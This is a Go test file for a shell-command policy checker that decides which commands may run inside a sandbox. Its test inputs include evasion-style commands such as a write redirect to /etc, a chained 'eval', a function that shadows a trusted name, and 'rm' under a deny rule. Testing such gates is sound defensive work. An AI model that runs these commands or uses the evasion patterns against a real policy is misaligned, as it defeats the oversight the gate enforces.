			t.Errorf("sandbox %s: got %s (%s), want %s", mode, got.Kind, got.Reason, want)
		}
	}
}

func TestDenialOutsideSegments(t *testing.T) {
	for command, want := range map[string]string{
		"git status > out":            "",
		"git status > /etc/x":         "write redirect escapes the allowed directories: /etc/x",
		"[[ $X ]] && git status":      "parameter or arithmetic expansion is not allowed",
		"[[ $X ]] && git status > /x": "write redirect escapes the allowed directories: /x",
		"git $X":                      "",
		"A=$X git status":             "",
	} {
		if got := denialOutsideSegments(command, "/p", Environ{}); (got == "") != (want == "") || !strings.HasPrefix(got, want) {
			t.Errorf("%q: %q, want %q", command, got, want)
		}
	}
}

func TestBestCase(t *testing.T) {
	f := newFixture(t).install("sandbox nono\ntrust $BIN\ndeny git ANY\ndeny STDIN ANY\n", "default deny\n")
	f.Exe("git", "grep")
	for _, c := range []struct{ command, kinds, hopeless string }{
		{"git push", "allow", ""},
		{"git log | grep x", "allow allow", ""},
		{"git push && eval x", "allow deny", ""},
		{"git push > /etc/x", "allow", "write redirect escapes the allowed directories: /etc/x"},
		{"git push > /etc/x && eval x", "allow deny", "write redirect escapes the allowed directories: /etc/x"},
		{"git push $X", "deny", ""},
		{"# nothing to run", "", ""},
		{"f() { git push; }", "", "function declarations are not allowed (a function may shadow a trusted name)"},
	} {
		logs, hopeless := BestCase(c.command, f.Proj, f.loads(), f.env)
		var kinds []string
		for _, cl := range logs {
			kinds = append(kinds, cl.Kind.String())
		}
		if got := strings.Join(kinds, " "); got != c.kinds || hopeless != c.hopeless {
			t.Errorf("%q: %q, hopeless %q; want %q, %q", c.command, got, hopeless, c.kinds, c.hopeless)
		}
	}
	if _, hopeless := BestCase("git push", f.Proj, denyAllPolicy("broken rules"), f.env); hopeless != "broken rules" {
		t.Errorf("deny-all policy: hopeless %q", hopeless)
	}
	policy := f.loads()
	BestCase("git push", f.Proj, policy, f.env)
	if got, _ := Decide("git push", f.Proj, policy, f.env); got.Kind != KindDeny {
		t.Errorf("BestCase changed the policy: %+v", got)
	}
	if got, _ := Decide("git push", f.Proj, policy, Environ{path: f.Bin}); !strings.HasPrefix(got.Reason, "sandbox gate:") {
		t.Errorf("outside the sandbox: %+v", got)
	}
	if got, _ := Decide("git push", f.Proj, policy, Environ{path: f.Bin}.AssumeSandboxed()); !strings.HasPrefix(got.Reason, "denied by rule") {
		t.Errorf("assuming a sandbox: %+v", got)
	}
}

func TestSegmentLog(t *testing.T) {
	f := newPolicy(t, "deny rm ANY reason \"delete by name\"\n")
	_, logs := Decide(`git status "$(echo)" < x && rm x`, f.Proj, f.loads(), f.env)
	type line struct{ argv, tokens, resolved, decision, rule, reason string }
	var got []line
	for _, cl := range logs {
		got = append(got, line{strings.Join(cl.Argv, " "), strings.Join(cl.Tokens(), " "), cl.Resolved, cl.Kind.String(), cl.Rule, cl.Reason()})
	}
	want := []line{
		{"git status <subst>", "git status " + substToken, f.Bin + "/git", "allow", "allow git status ANY", ""},
		{"echo", "echo", "builtin", "allow", "", ""},
		{"rm x", "rm x", f.Bin + "/rm", "deny", "deny rm ANY", "denied by rule: deny rm ANY — delete by name"},
	}
	if !slices.Equal(got, want) || !logs[0].StdinFed || logs[1].StdinFed {
		t.Errorf("got  %q\nwant %q", got, want)
	}
}
